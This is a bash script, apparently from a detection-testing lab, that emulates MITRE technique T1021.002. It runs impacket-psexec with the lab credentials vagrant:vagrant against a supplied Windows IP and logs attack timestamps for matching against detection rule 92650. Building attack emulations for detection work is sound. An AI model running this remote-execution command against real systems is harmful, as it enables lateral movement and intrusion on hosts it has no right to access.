#!/usr/bin/env bash
# T-11 (T1021.002): impacket-psexec. LITERAL (docs/bitacora.md:1091).
# Termina con STATUS_PIPE_BROKEN en la ejecución original; eso no impidió
# la detección (92650) y no se trata como fallo de este script.
set -euo pipefail
source /vagrant-attacks/lib.sh
OBJETIVO="${1:?uso: T-11.sh <ip-victima-windows>}"
guardar_destino "$OBJETIVO"

echo "t_attack=$(date -u -Is)"
impacket-psexec "vagrant:vagrant@$OBJETIVO" <<< "exit" || true
echo "fin=$(date -u -Is)"
